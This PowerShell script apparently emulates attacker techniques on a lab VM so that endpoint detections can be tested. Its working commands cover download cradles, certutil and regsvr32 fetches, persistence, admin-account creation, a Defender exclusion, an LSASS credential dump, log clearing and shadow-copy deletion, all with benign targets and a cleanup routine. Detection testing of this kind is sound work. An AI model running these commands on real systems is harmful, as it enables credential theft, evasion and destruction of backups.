<#
.SYNOPSIS
  PerimeterWatch - endpoint adversary emulation (run on the Windows victim VM only).
  Each scenario produces the telemetry for one or more PW detections using benign
  payloads (whoami, notepad, a text file). -Cleanup reverses every change.

.EXAMPLE
  .\emulate-endpoint.ps1 -List
  .\emulate-endpoint.ps1 -Scenario PW-001,PW-013
  .\emulate-endpoint.ps1 -All                       # everything except credential access + impact
  .\emulate-endpoint.ps1 -All -IncludeHighImpact    # adds LSASS dump, shadow copy delete, log clear
  .\emulate-endpoint.ps1 -Cleanup

.NOTES
  Lab use only. Snapshot the VM first. Run elevated. Defender may block some steps:
  a blocked step still generates the process telemetry the detection needs, so record it as
  "blocked by Defender" in reports/validation-results.md rather than disabling protection.
#>
[CmdletBinding()]
param(
  [string[]]$Scenario,
  [switch]$All,
  [switch]$IncludeHighImpact,
  [switch]$Cleanup,
  [switch]$List
)
$ErrorActionPreference = "Continue"
$tmp      = "$env:LOCALAPPDATA\Temp"
$marker   = "PW-EMU"
$logFile  = "C:\PerimeterWatch\emulation-log.csv"
New-Item -ItemType Directory -Force -Path (Split-Path $logFile) | Out-Null

function Log($id, $note) {
  $row = [pscustomobject]@{ TimeUtc = (Get-Date).ToUniversalTime().ToString("s"); Scenario = $id; Host = $env:COMPUTERNAME; Note = $note }
  $row | Export-Csv $logFile -Append -NoTypeInformation
  Write-Host ("[{0}] {1}" -f $id, $note)
}

$scenarios = [ordered]@{
  "PW-001" = @{ Desc = "Encoded PowerShell"; Run = {
      $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("whoami; Write-Output $marker"))
      powershell.exe -NoProfile -EncodedCommand $enc | Out-Null } }
  "PW-002" = @{ Desc = "Download cradle (IEX + WebClient, benign content)"; Run = {
      powershell.exe -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('http://example.com') 2>`$null" | Out-Null } }
  "PW-004" = @{ Desc = "certutil download (also PW-023, PW-024)"; Run = {
      certutil.exe -urlcache -split -f "http://example.com/" "$tmp\pw-cert.exe" | Out-Null } }
  "PW-005" = @{ Desc = "mshta inline javascript"; Run = {
      Start-Process mshta.exe -ArgumentList "javascript:close();" -Wait } }
  "PW-006" = @{ Desc = "rundll32 running inline javascript via mshtml"; Run = {
      Start-Process rundll32.exe -ArgumentList 'javascript:"\..\mshtml,RunHTMLApplication ";window.close();' -Wait } }
  "PW-007" = @{ Desc = "regsvr32 remote scriptlet (benign URL, load fails)"; Run = {
      Start-Process regsvr32.exe -ArgumentList "/s /n /u /i:http://example.com/pw.sct scrobj.dll" -Wait } }
  "PW-008" = @{ Desc = "Process created through WMI"; Run = {
      Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = "cmd.exe /c whoami" } | Out-Null } }
  "PW-009" = @{ Desc = "Local PsExec as SYSTEM (downloads Sysinternals PsExec)"; Run = {
      if (-not (Test-Path "C:\PerimeterWatch\PsExec64.exe")) {
        Invoke-WebRequest "https://download.sysinternals.com/files/PSTools.zip" -OutFile "C:\PerimeterWatch\PSTools.zip" -UseBasicParsing
        Expand-Archive "C:\PerimeterWatch\PSTools.zip" -DestinationPath "C:\PerimeterWatch" -Force }
      & "C:\PerimeterWatch\PsExec64.exe" -accepteula -nobanner -s cmd.exe /c whoami 2>$null | Out-Null } }
  "PW-010" = @{ Desc = "Execute from C:\Users\Public"; Run = {
      Copy-Item "$env:WINDIR\System32\whoami.exe" "C:\Users\Public\pw-whoami.exe" -Force
      & "C:\Users\Public\pw-whoami.exe" | Out-Null } }
  "PW-013" = @{ Desc = "Run-key persistence (notepad)"; Run = {
      New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "PW-EMU" -Value "notepad.exe" -Force | Out-Null } }
  "PW-014" = @{ Desc = "Scheduled task"; Run = {
      schtasks.exe /create /tn "PW-EMU" /tr "notepad.exe" /sc onlogon /f | Out-Null } }
  "PW-015" = @{ Desc = "Service creation (never started)"; Run = {
      sc.exe create PWEMU binPath= "C:\Windows\System32\notepad.exe" start= demand | Out-Null } }
  "PW-016" = @{ Desc = "Local user creation (also PW-017)"; Run = {
      net.exe user pw-emu "Pw-Emu-$(Get-Random)!" /add | Out-Null
      net.exe localgroup administrators pw-emu /add | Out-Null } }
  "PW-018" = @{ Desc = "Defender exclusion added (reverted in cleanup)"; Run = {
      powershell.exe -NoProfile -Command "Add-MpPreference -ExclusionPath 'C:\PW-EMU-does-not-exist'" } }
  "PW-021" = @{ Desc = "Discovery burst (also PW-022)"; Run = {
      whoami.exe /all | Out-Null; systeminfo.exe | Out-Null; ipconfig.exe /all | Out-Null
      tasklist.exe | Out-Null; netstat.exe -ano | Out-Null; nltest.exe /domain_trusts 2>$null | Out-Null } }
  "PW-025" = @{ Desc = "Long DNS label (also Suricata PW-029)"; Run = {
      $label = -join ((97..122) | Get-Random -Count 26 | ForEach-Object {[char]$_}) + "0123456789abcdefghij"
      Resolve-DnsName "$label.example.com" -ErrorAction SilentlyContinue | Out-Null } }
  "PW-030" = @{ Desc = "Scripted HTTP clients leaving the LAN (Suricata)"; Run = {
      curl.exe -s http://example.com -o NUL
      Invoke-WebRequest http://example.com -UseBasicParsing | Out-Null } }
}

$highImpact = [ordered]@{
  "PW-012" = @{ Desc = "LSASS dump via comsvcs MiniDump (also PW-011)"; Run = {
      $lsass = (Get-Process lsass).Id
      Start-Process rundll32.exe -ArgumentList "C:\Windows\System32\comsvcs.dll, MiniDump $lsass $tmp\pw-lsass.dmp full" -Wait
      Start-Sleep 2; Remove-Item "$tmp\pw-lsass.dmp" -Force -ErrorAction SilentlyContinue } }
  "PW-019" = @{ Desc = "Clear the 'Windows PowerShell' classic log"; Run = {
      wevtutil.exe cl "Windows PowerShell" } }
  "PW-020" = @{ Desc = "Shadow copy deletion (lab VM only)"; Run = {
      vssadmin.exe delete shadows /all /quiet } }
}

function Invoke-Cleanup {
  Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "PW-EMU" -ErrorAction SilentlyContinue
  schtasks.exe /delete /tn "PW-EMU" /f 2>$null | Out-Null
  sc.exe delete PWEMU 2>$null | Out-Null
  net.exe user pw-emu /delete 2>$null | Out-Null
  Remove-MpPreference -ExclusionPath "C:\PW-EMU-does-not-exist" -ErrorAction SilentlyContinue
  Remove-Item "C:\Users\Public\pw-whoami.exe", "$tmp\pw-cert.exe", "$tmp\pw-lsass.dmp" -Force -ErrorAction SilentlyContinue
  certutil.exe -urlcache "http://example.com/" delete 2>$null | Out-Null
  Log "CLEANUP" "All emulation artefacts removed"
}

if ($List) {
  foreach ($set in @($scenarios, $highImpact)) {
    foreach ($e in $set.GetEnumerator()) { "{0}  {1}" -f $e.Key, $e.Value.Desc }
  }
  "(PW-011, PW-012, PW-019 and PW-020 need -IncludeHighImpact)"
  return
}
if ($Cleanup) { Invoke-Cleanup; return }

$run = [ordered]@{}
if ($All) { $scenarios.GetEnumerator() | ForEach-Object { $run[$_.Key] = $_.Value } }
if ($All -and $IncludeHighImpact) { $highImpact.GetEnumerator() | ForEach-Object { $run[$_.Key] = $_.Value } }
foreach ($id in $Scenario) {
  if ($scenarios.Contains($id)) { $run[$id] = $scenarios[$id] }
  elseif ($highImpact.Contains($id)) {
    if (-not $IncludeHighImpact) { Write-Warning "$id is high-impact; add -IncludeHighImpact to run it."; continue }
    $run[$id] = $highImpact[$id]
  } else { Write-Warning "Unknown scenario $id (use -List)" }
}
if ($run.Count -eq 0) { Write-Host "Nothing to run. Use -List, -Scenario, -All or -Cleanup."; return }

foreach ($entry in $run.GetEnumerator()) {
  try { & $entry.Value.Run; Log $entry.Key $entry.Value.Desc }
  catch { Log $entry.Key ("FAILED/BLOCKED: " + $_.Exception.Message) }
  Start-Sleep 3
}
Write-Host "`nDone. Times are logged in $logFile - match them to alerts in Wazuh, then run -Cleanup."
